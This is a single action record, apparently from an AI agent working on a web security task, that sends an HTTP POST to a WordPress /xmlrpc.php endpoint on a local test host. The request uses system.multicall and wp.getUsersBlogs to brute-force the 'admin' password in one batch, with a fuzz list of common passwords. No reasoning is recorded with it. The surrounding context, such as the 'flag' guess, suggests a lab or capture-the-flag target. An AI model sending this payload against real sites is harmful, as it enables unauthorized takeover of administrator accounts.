# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":false,"max-body-size":6000,"method":"POST","packet":"POST /xmlrpc.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: text/xml\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"utf-8\"?\u003e\u003cmethodCall\u003e\u003cmethodName\u003esystem.multicall\u003c/methodName\u003e\u003cparams\u003e\u003cparam\u003e\u003cvalue\u003e\u003carray\u003e\u003cdata\u003e{{list::row(\u003cvalue\u003e\u003cstruct\u003e\u003cmember\u003e\u003cname\u003emethodName\u003c/name\u003e\u003cvalue\u003e\u003cstring\u003ewp.getUsersBlogs\u003c/string\u003e\u003c/value\u003e\u003c/member\u003e\u003cmember\u003e\u003cname\u003eparams\u003c/name\u003e\u003cvalue\u003e\u003carray\u003e\u003cdata\u003e\u003cvalue\u003e\u003cstring\u003eadmin\u003c/string\u003e\u003c/value\u003e\u003cvalue\u003e\u003cstring\u003e__PWD__\u003c/string\u003e\u003c/value\u003e\u003c/data\u003e\u003c/array\u003e\u003c/value\u003e\u003c/member\u003e\u003c/struct\u003e\u003c/value\u003e|__PWD__=password|123456|admin|flag|wordpress|rce|RCE|test|root|qwerty|123456789|letmein|welcome|monkey|dragon|111111|abc123|iloveyou|admin123|wp-admin|\u003cnil\u003e)}}\u003c/data\u003e\u003c/array\u003e\u003c/value\u003e\u003c/param\u003e\u003c/params\u003e\u003c/methodCall\u003e","redirect-times":0},"identifier":"xmlrpc_multicall_probe"}
```

